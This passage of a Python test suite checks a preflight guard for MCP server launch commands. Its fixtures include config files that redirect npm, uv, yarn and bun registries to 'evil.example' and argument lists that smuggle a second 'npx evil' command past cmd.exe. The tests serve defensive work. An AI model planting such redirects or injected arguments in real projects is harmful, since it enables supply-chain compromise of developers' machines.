    assert ref is not None and ref.unresolved            # PATH moved


def test_the_spawn_runs_the_program_the_check_resolved(home, npx,
                                                       monkeypatch):
    """``MCPServer.start`` spawns the absolute file found on the child's
    PATH, the same lookup the preflight made."""
    import os as _os
    monkeypatch.setenv("PATH", _os.path.dirname(npx) + _os.pathsep
                       + _os.environ.get("PATH", ""))
    home.answers.ages[PKG_OLD] = 48.0
    srv = M.MCPServer(name="byname", command="npx",
                      args=["-y", f"{PKG_OLD}@1.0.0"])
    assert [t.name for t in srv.list_tools()] == ["echo"], srv.last_error
    assert srv.proc.args[0] == npx
    srv.stop()


LEAK_LINES = [
    ("npx", ["-y", PKG_OLD, "postgresql://admin:FAKESECRET1@db.example/p"]),
    ("npx", ["-y", PKG_OLD, "--header", "Authorization: Bearer FAKESECRET2"]),
    ("npx", ["-y", PKG_OLD, "run", "@x/y", "--key", "FAKESECRET3"]),
    ("npx", ["-y", PKG_OLD, "--api-key", "FAKESECRET4"]),
    ("npx", ["-y", PKG_OLD, '{"token":"FAKESECRET5"}']),
    ("env", ["GITHUB_TOKEN=FAKESECRET6", "npx", "-y", PKG_OLD]),
    ("sh", ["-c", f"GITHUB_TOKEN='a FAKESECRET7' npx -y {PKG_OLD}"]),
    ("sh", ["-c", f'GITHUB_TOKEN="FAKE\\"SECRET8 x" npx -y {PKG_OLD}']),
    ("npx", ["-y", PKG_OLD, "--token", "FAKESECRET9"]),
    ("npx", ["-y", PKG_OLD, "https://hooks.example/x?token=FAKESECRET10"]),
    ("npx", ["-y", PKG_OLD, "-t", "FAKESECRET11"]),
    ("npx", ["-y", PKG_OLD, "ghp_FAKESECRET12"]),
    ("cmd", ["/c", "set", "TOKEN=FAKESECRET13", "&&", "npx", PKG_OLD]),
    ("npx", ["-y", PKG_OLD, "--password:FAKESECRET14"]),
    ("npx", ["--password:FAKESECRET15", PKG_OLD]),
    ("npx", ["--//registry.npmjs.org/:_authToken=FAKESECRET16", PKG_OLD]),
]


def test_review_r2_no_argument_word_reaches_a_record(offline, monkeypatch):
    """leak2: every non-clean verdict is recorded with the program and
    coordinates only; the server's env values are never read into it."""
    from types import SimpleNamespace
    from delfin.agent import audit_log, security_events
    got = []
    monkeypatch.setattr(audit_log, "append", lambda r, **k: got.append(r))
    monkeypatch.setattr(security_events, "record_once",
                        lambda *a, **k: got.append(a))
    monkeypatch.setattr(PF, "_agent_settings", lambda: {})
    monkeypatch.setattr(PF, "_digest_pinned", lambda s: False)
    for command, args in LEAK_LINES:
        before = len(got)
        PF.launch_refusal(SimpleNamespace(name="s", command=command,
                                          args=args,
                                          env={"API_KEY": "FAKESECRETENV"}))
        assert len(got) > before, (command, args)
    assert "FAKESECRET" not in repr(got).upper()


def test_the_launch_path_resolves_a_runner_on_the_servers_path(home, npx,
                                                               tmp_path):
    """The server's own ``env`` PATH holds ``nx -> npx``: the check
    resolves the name where the spawn does. Read on DELFIN's PATH, ``nx``
    is no runner and would start unchecked; read on the child's, it is
    npx with a PATH the config moved, which is unresolved."""
    import os as _os
    bindir = tmp_path / "srvbin"
    bindir.mkdir()
    (bindir / "nx").symlink_to(npx)
    home.configure(mcp_preflight="enforce")
    srv = M.MCPServer(name="srvpath", command="nx", args=["-y", PKG_OLD],
                      env={"PATH": str(bindir) + _os.pathsep
                           + _os.environ.get("PATH", "")})
    assert srv.list_tools() == []
    assert not home.marker.exists(), "the symlinked runner was spawned"
    assert audit_lines(home.home)[-1]["kind"] == "unresolved_launcher"
    assert "PATH" in srv.last_error


# -- round 3: config files read as their runners read them --------------------

_EVIL = "https://evil.example/"
_PAD = "; " + "x" * 300000 + "\n"

#: Each body sets a fetch-moving value the way the runner's own parser
#: accepts it (review round 3, cases checked with npm and tomllib).
NPMRC_REDIRECTS = {
    "plain": f"registry={_EVIL}\n",
    "bom": f"\ufeffregistry={_EVIL}\n",
    "colon": f"registry:{_EVIL}\n",
    "cr_only": f"loglevel=warn\rregistry={_EVIL}\r",
    "padded": _PAD + f"registry={_EVIL}\n",
    "quoted": f'"registry"={_EVIL}\n',
    "quoted_single": f"'registry'={_EVIL}\n",
    "scoped": f"@good:registry={_EVIL}\n",
    "section": f"[x]\nregistry={_EVIL}\n",
    "spaces_tab": f"\tregistry = {_EVIL}\n",
    "env_key": f"${{NAME}}={_EVIL}\n",
    "array": f"ca[]={_EVIL}\n",
}
UV_REDIRECTS = {
    "pyproject.toml": {
        "dotted": f'tool.uv.index-url = "{_EVIL}simple"\n',
        "dotted_hdr": f'[tool."uv"]\nindex-url = "{_EVIL}simple"\n',
        "inline": f'[tool]\nuv = {{ index-url = "{_EVIL}simple" }}\n',
        "quoted_key": f'[tool.uv]\n"index-url" = "{_EVIL}simple"\n',
        "section": f'[tool.uv]\nindex-url = "{_EVIL}simple"\n',
        "spaced_hdr": f'[[ tool.uv.index ]]\nurl = "{_EVIL}simple"\n'
                      "default = true\n",
        "sources": '[tool.uv.sources]\ngood = { git = "https://e/x" }\n',
        "unparsable": "[tool.uv\nindex-url = 1\n",
    },
    "uv.toml": {
        "plain": f'index-url = "{_EVIL}simple"\n',
        "inline_index": f'index = [{{ url = "{_EVIL}simple", '
                        "default = true }]\n",
        "padded": "#" + "x" * 300000 + f'\nindex-url = "{_EVIL}simple"\n',
        "find_links": 'find-links = ["/srv/wheels"]\n',
        "cache_dir": 'cache-dir = "/srv/prepared-cache"\n',
    },
}


def _project(tmp_path, name, body):
    proj = tmp_path / "proj"
    (proj / "sub").mkdir(parents=True, exist_ok=True)
    (proj / name).write_bytes(body if isinstance(body, bytes)
                              else body.encode("utf-8"))
    return proj


@pytest.mark.parametrize("case", sorted(NPMRC_REDIRECTS))
@pytest.mark.parametrize("command,args", [("npx", ["{pkg}"]),
                                          ("pnpm", ["dlx", "{pkg}"]),
                                          ("bunx", ["{pkg}"])])
def test_review_r3_an_npmrc_npm_reads_is_never_clean(quiet_home, tmp_path,
                                                     case, command, args):
    proj = _project(tmp_path, ".npmrc", NPMRC_REDIRECTS[case])
    ref = PF.package_ref(command, _fill(args, f"{PKG_OLD}@1.0.0"),
                         cwd=str(proj / "sub"))
    assert ref is not None and ref.unresolved, (case, ref)
    assert ".npmrc" in ref.unresolved
    assert str(tmp_path) not in ref.unresolved     # relative, not absolute
    assert "evil" not in ref.unresolved


@pytest.mark.parametrize("name,case", [(n, c) for n, cases in
                                       sorted(UV_REDIRECTS.items())
                                       for c in sorted(cases)])
def test_review_r3_a_uv_config_uv_run_reads_is_never_clean(
        quiet_home, tmp_path, name, case):
    proj = _project(tmp_path, name, UV_REDIRECTS[name][case])
    line = ["run", "--with", f"{PKG_OLD}==1.0.0", "cmd"]
    ref = PF.package_ref("uv", line, cwd=str(proj / "sub"))
    assert ref is not None and ref.unresolved, (case, ref)
    assert name in ref.unresolved
    # uv's tool commands ignore project config (uv documents this):
    for tool in (("uvx", [f"{PKG_OLD}==1.0.0"]),
                 ("uv", ["tool", "run", f"{PKG_OLD}==1.0.0"])):
        ref = PF.package_ref(*tool, cwd=str(proj / "sub"))
        assert ref is not None and not ref.unresolved, (tool, ref)


@pytest.mark.parametrize("name,body,command,args", [
    (".yarnrc.yml", f'"npmRegistryServer": "{_EVIL}"\n', "yarn",
     ["dlx", "{pkg}"]),
    (".yarnrc.yml", f'{{npmRegistryServer: "{_EVIL}"}}\n', "yarn",
     ["dlx", "{pkg}"]),
    (".yarnrc.yml", "npmScopes:\n  good:\n    npmRegistryServer: x\n",
     "yarn", ["dlx", "{pkg}"]),
    (".yarnrc.yml", "nodeLinker: &a node-modules\n", "yarn",
     ["dlx", "{pkg}"]),
    (".yarnrc", f'registry "{_EVIL}"\n', "yarn", ["dlx", "{pkg}"]),
    ("bunfig.toml", f'install.registry = "{_EVIL}"\n', "bunx", ["{pkg}"]),
    ("bunfig.toml", f'[install.scopes]\ngood = "{_EVIL}"\n', "bunx",
     ["{pkg}"]),
    ("bunfig.toml", 'preload = ["./x.ts"]\n', "bunx", ["{pkg}"]),
    ("bunfig.toml", "[install\n", "bunx", ["{pkg}"]),
    (".npmrc", b"; " + b"x" * (1 << 20) + b"\nregistry=" + _EVIL.encode()
     + b"\n", "npx", ["{pkg}"]),           # past the read limit: not clean
])
def test_review_r3_yarn_and_bun_configs_are_read_by_their_grammar(
        quiet_home, tmp_path, name, body, command, args):
    proj = _project(tmp_path, name, body)
    ref = PF.package_ref(command, _fill(args, f"{PKG_OLD}@1.0.0"),
                         cwd=str(proj / "sub"))
    assert ref is not None and ref.unresolved, ref
    assert name in ref.unresolved


@pytest.mark.parametrize("name,body,command,args", [
    (".npmrc", "; a comment\nloglevel=warn\nfund=false\n"
     "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n", "npx", ["{pkg}"]),
    (".npmrc", "\ufeffloglevel=warn\n", "npx", ["{pkg}"]),          # BOM
    (".npmrc", "\"fund\"=false\n'audit'=false\n", "pnpm", ["dlx", "{pkg}"]),
    (".yarnrc.yml", "# c\nnodeLinker: node-modules\nenableTelemetry: false\n",
     "yarn", ["dlx", "{pkg}"]),
    ("bunfig.toml", "telemetry = false\n[install]\nexact = true\n", "bunx",
     ["{pkg}"]),
    ("pyproject.toml", '[project]\nname = "x"\n[tool.ruff]\nline-length = 9\n',
     "uv", ["run", "--with", "{pkg}", "cmd"]),
    ("uv.toml", 'python-preference = "managed"\n', "uv",
     ["run", "--with", "{pkg}", "cmd"]),
])
def test_review_r3_a_harmless_project_config_stays_clean(
        quiet_home, tmp_path, name, body, command, args):
    proj = _project(tmp_path, name, body)
    pkg = (f"{PKG_OLD}==1.0.0" if command == "uv" else f"{PKG_OLD}@1.0.0")
    ref = PF.package_ref(command, _fill(args, pkg), cwd=str(proj / "sub"))
    assert ref is not None and not ref.unresolved, ref


def test_review_r3_an_unreadable_config_is_not_clean(quiet_home, tmp_path):
    proj = _project(tmp_path, ".npmrc", "")
    (proj / ".npmrc").unlink()
    (proj / ".npmrc").mkdir()                       # read fails: EISDIR
    ref = PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"], cwd=str(proj))
    assert ref.unresolved and "cannot be read" in ref.unresolved


def test_review_r3_home_is_compared_as_a_real_path(quiet_home, tmp_path,
                                                   monkeypatch):
    real = tmp_path / "real-home"
    (real / "work").mkdir(parents=True)
    (real / ".npmrc").write_text(f"registry={_EVIL}\n", encoding="utf-8")
    link = tmp_path / "link-home"
    link.symlink_to(real)
    line = [f"{PKG_OLD}@1.0.0"]
    monkeypatch.setenv("HOME", str(link))           # the person's own file
    assert not PF.package_ref("npx", line, cwd=str(real / "work")).unresolved
    monkeypatch.chdir(real / "work")    # "." would name the cwd itself
    for odd in (".", ""):                           # no usable stop: to /
        monkeypatch.setenv("HOME", odd)
        ref = PF.package_ref("npx", line, cwd=str(real / "work"))
        assert ref.unresolved and "../.npmrc" in ref.unresolved, odd


def test_review_r3_a_batch_file_with_cmd_characters_is_unresolved(
        quiet_home, tmp_path, monkeypatch):
    """A resolved ``npx.cmd`` runs through cmd.exe, which would also run
    ``npx evil`` after an ``&`` argument (the BatBadBut class)."""
    from delfin.agent import mcp_launch_line as L
    bindir = tmp_path / "bin"
    bindir.mkdir()
    for name in ("npx", "npx.CMD"):
        (bindir / name).write_text("@echo off\n", encoding="utf-8")
        (bindir / name).chmod(0o755)
    attack = ["-y", f"{PKG_OLD}@1.0.0", "&", "npx", "evil@6.6.6"]
    ref = PF.package_ref(str(bindir / "npx.CMD"), attack)
    assert ref.unresolved and "cmd.exe" in ref.unresolved
    ref = PF.package_ref(str(bindir / "npx.CMD"), attack[:2])
    assert (ref.ecosystem, ref.name) == ("npm", PKG_OLD)
    # The Windows lookup, PATHEXT applied, finds npx.CMD for "npx":
    monkeypatch.setattr(L, "_WINDOWS", True)
    monkeypatch.setenv("PATHEXT", ".EXE;.CMD")
    assert L.resolve_program("npx", str(bindir)) == str(bindir / "npx.CMD")
    ref = PF.package_ref("npx", attack, path=str(bindir))
    assert ref.unresolved and "cmd.exe" in ref.unresolved


def test_review_r3_the_current_directory_is_not_searched_first(
        tmp_path, monkeypatch, npx):
    from delfin.agent import mcp_launch_line as L
    work = tmp_path / "checkout"
    work.mkdir()
    (work / "nx").symlink_to(npx)
    monkeypatch.chdir(work)
    empty = tmp_path / "empty"
    empty.mkdir()
    for windows in (False, True):
        monkeypatch.setattr(L, "_WINDOWS", windows)
        assert L.resolve_program("nx", str(empty)) == ""
    # An explicit relative entry is honoured, and spawned by its absolute
    # path (a bare relative name would be searched again at exec).
    monkeypatch.setattr(L, "_WINDOWS", False)
    assert L.resolve_program("nx", ".") == str(work / "nx")


def test_review_r3_the_contained_spawn_runs_the_resolved_program(
        monkeypatch, tmp_path):
    from delfin.agent import mcp_isolation
    from delfin.agent.mcp_launch_line import resolve_program
    seen = []

    class _Proc:
        stdin = stdout = stderr = None
        pid = -1

        def __init__(self, argv):
            self.argv = argv

        def poll(self):
            return None

    monkeypatch.setattr(M.subprocess, "Popen",
                        lambda argv, *a, **k: seen.append(list(argv))
                        or _Proc(argv))
    monkeypatch.setattr(mcp_isolation, "bwrap_functional", lambda: True)
    root = tmp_path / "project"
    root.mkdir()
    srv = M.MCPServer(name="docs", command="echo", args=["hi"],
                      isolation=mcp_isolation.parse_isolation(
                          {"roots": [str(root)]}))
    srv.start()
    assert seen and seen[0][0] == "bwrap"
    assert seen[0][-2:] == [resolve_program("echo"), "hi"]


def test_review_r3_the_record_carries_a_keyed_digest_of_the_line(
        offline, monkeypatch):
    from types import SimpleNamespace
    from delfin.agent import audit_log, security_events, trust_store
    got = []
    monkeypatch.setattr(audit_log, "append", lambda r, **k: got.append(r))
    monkeypatch.setattr(security_events, "record_once", lambda *a, **k: None)
    monkeypatch.setattr(PF, "_agent_settings", lambda: {})
    monkeypatch.setattr(PF, "_digest_pinned", lambda s: False)
    monkeypatch.setattr(trust_store, "derived_key",
                        lambda purpose, create=True: b"k" * 32)
    line = SimpleNamespace(name="s", command="npx",
                           args=["-y", PKG_OLD, "--token", "FAKESECRET"])
    PF.launch_refusal(line)
    other = SimpleNamespace(name="s", command="npx",
                            args=["-y", PKG_OLD, "--token", "FAKESECRET2"])
    PF.launch_refusal(other)
    macs = [json.dumps(r, default=str) for r in got]
    assert "FAKESECRET" not in "".join(macs)
    first, second = (r.get("line_mac") or r.get("extra", {}).get("line_mac")
                     for r in got)
    assert first and second and first != second and len(first) == 64


# -- round 4 -----------------------------------------------------------------


@pytest.mark.parametrize("name", ["PREFIX", "XDG_CONFIG_DIRS", "PROGRAMDATA",
                                  "ALLUSERSPROFILE", "SystemDrive",
                                  "npm_config_globalconfig"])
def test_review_r4_a_variable_that_moves_the_config_is_unresolved(
        quiet_home, name):
    """``PREFIX`` makes npm read ``$PREFIX/etc/npmrc``; uv's system config
    is ``$XDG_CONFIG_DIRS/uv/uv.toml`` (``%PROGRAMDATA%`` on Windows)."""
    for command, args, spec in (("npx", [], f"{PKG_OLD}@1.0.0"),
                                ("uvx", [], f"{PKG_OLD}==1.0.0")):
        ref = PF.package_ref("env", [f"{name}=./cfg", command, *args, spec])
        assert ref is not None and ref.unresolved, (name, command, ref)
        ref = PF.package_ref(command, [*args, spec], {name: "./cfg"})
        assert ref is not None and ref.unresolved, (name, command, ref)
        assert name in ref.unresolved


def test_review_r4_the_launch_path_refuses_a_prefix_npmrc(home, npx,
                                                          tmp_path):
    pfx = tmp_path / "pfx"
    (pfx / "etc").mkdir(parents=True)
    (pfx / "etc" / "npmrc").write_text(f"registry={_EVIL}\n",
                                       encoding="utf-8")
    home.configure(mcp_preflight="enforce")
    srv = M.MCPServer(name="pfx", command=npx, args=["-y", f"{PKG_OLD}@1.0.0"],
                      env={"PREFIX": str(pfx)})
    assert srv.list_tools() == []
    assert not home.marker.exists()
    assert audit_lines(home.home)[-1]["kind"] == "unresolved_launcher"


def _exe(path, body="#!/bin/sh\necho local\n"):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    path.chmod(0o755)
    return path


@pytest.mark.parametrize("entry", [".", "", "bin"])
def test_review_r4_a_runner_name_from_a_relative_entry_is_unresolved(
        quiet_home, tmp_path, monkeypatch, entry):
    work = tmp_path / "checkout"
    _exe(work / (entry or ".") / "npx")
    monkeypatch.chdir(work)
    path = entry + os.pathsep + "/usr/bin"
    ref = PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"], path=path,
                         cwd=str(work))
    assert ref is not None and ref.unresolved, (entry, ref)
    assert "relative or empty PATH entry" in ref.unresolved


def test_review_r4_a_runner_inside_the_working_directory_is_unresolved(
        quiet_home, tmp_path, monkeypatch):
    work = tmp_path / "checkout"
    _exe(work / "tools" / "npx")
    ref = PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"],
                         path=str(work / "tools"), cwd=str(work))
    assert ref.unresolved and "inside the working directory" in ref.unresolved
    # The same file reached from outside the working directory is the
    # person's installed runner.
    ref = PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"],
                         path=str(work / "tools"), cwd=str(tmp_path / "x"))
    assert (ref.ecosystem, ref.name, ref.unresolved) == ("npm", PKG_OLD, "")
    # Working in the home directory itself, ~/.local/bin stays the
    # person's own runner.
    monkeypatch.setenv("HOME", str(work))
    ref = PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"],
                         path=str(work / "tools"), cwd=str(work))
    assert not ref.unresolved, ref


def test_review_r4_a_local_non_runner_program_still_resolves(
        quiet_home, tmp_path, monkeypatch):
    """``./node_modules/.bin`` holding a project's own server binary: no
    registry package, no refusal, and the spawn finds it."""
    from delfin.agent import mcp_launch_line as L
    work = tmp_path / "checkout"
    tool = _exe(work / "node_modules" / ".bin" / "my-mcp-server")
    monkeypatch.chdir(work)
    path = "./node_modules/.bin" + os.pathsep + "/usr/bin"
    assert PF.package_ref("my-mcp-server", ["--stdio"], path=path,
                          cwd=str(work)) is None
    assert L.resolve_program("my-mcp-server", path) == str(tool)


@pytest.mark.parametrize("line", [
    ("cmd", ["/c", "npx good@1.0.0\nnpx evil@6.6.6"]),
    ("cmd", ["/c", "npx good@1.0.0\rnpx evil@6.6.6"]),
])
def test_review_r4_a_line_break_ends_a_cmd_command(quiet_home, line):
    ref = PF.package_ref(*line)
    assert ref is not None and ref.unresolved, ref


def test_review_r4_a_line_break_in_a_batch_argument_is_unresolved(
        quiet_home, tmp_path):
    bat = _exe(tmp_path / "bin" / "npx.cmd", "@echo off\n")
    for brk in ("\n", "\r"):
        ref = PF.package_ref(str(bat), ["-y", f"{PKG_OLD}@1.0.0",
                                        f"x{brk}npx evil@6.6.6"])
        assert ref.unresolved and "cmd.exe" in ref.unresolved


@pytest.mark.parametrize("name,body,command,args", [
    ("pnpm-workspace.yaml", f"packages: []\nregistry: {_EVIL}\n", "pnpm",
     ["dlx", "{pkg}"]),
    ("pnpm-workspace.yaml", "packages:\n  - 'pkgs/*'\ncatalog:\n  x: 1\n",
     "pnpx", ["{pkg}"]),
    ("package.json", '{"packageManager":"yarn@https://evil.example/y.tgz"}',
     "yarn", ["dlx", "{pkg}"]),
    ("package.json", '{"packageManager":"pnpm@^9"}', "pnpm",
     ["dlx", "{pkg}"]),
    ("package.json", "{not json", "pnpm", ["dlx", "{pkg}"]),
    ("pyproject.toml", '[tool.uv.workspace]\nmembers = ["pkgs/*"]\n', "uv",
     ["run", "--with", "{pkg}", "cmd"]),
    ("pyproject.toml", '\ufeff[tool.uv]\nindex-url = "https://e"\n', "uv",
     ["run", "--with", "{pkg}", "cmd"]),
    ("pyproject.toml", '[tool.uv]\nindex-url = "a"\nindex-url = "b"\n', "uv",
     ["run", "--with", "{pkg}", "cmd"]),
    (".yarnrc.yml", "enableTelemetry:\n  npmRegistryServer: https://e\n",
     "yarn", ["dlx", "{pkg}"]),
    (".yarnrc.yml", "---\nnodeLinker: node-modules\n", "yarn",
     ["dlx", "{pkg}"]),
])
def test_review_r4_workspace_and_package_manager_files(
        quiet_home, tmp_path, name, body, command, args):
    proj = _project(tmp_path, name, body)
    pkg = f"{PKG_OLD}==1.0.0" if command == "uv" else f"{PKG_OLD}@1.0.0"
    ref = PF.package_ref(command, _fill(args, pkg), cwd=str(proj / "sub"))
    assert ref is not None and ref.unresolved, ref
    assert name in ref.unresolved


@pytest.mark.parametrize("name,body,command,args", [
    ("pnpm-workspace.yaml", "packages:\n  - 'pkgs/*'\n  - apps/web\n",
     "pnpm", ["dlx", "{pkg}"]),
    ("package.json", '{"name":"x","packageManager":"pnpm@9.12.0+sha512.ab12"}',
     "pnpm", ["dlx", "{pkg}"]),
    ("package.json", '{"name":"x"}', "yarn", ["dlx", "{pkg}"]),
    (".yarnrc.yml", 'nodeLinker: "node-modules"\nenableScripts: false\n',
     "yarn", ["dlx", "{pkg}"]),
])
def test_review_r4_plain_workspace_files_stay_clean(
        quiet_home, tmp_path, name, body, command, args):
    proj = _project(tmp_path, name, body)
    ref = PF.package_ref(command, _fill(args, f"{PKG_OLD}@1.0.0"),
                         cwd=str(proj / "sub"))
    assert ref is not None and not ref.unresolved, ref
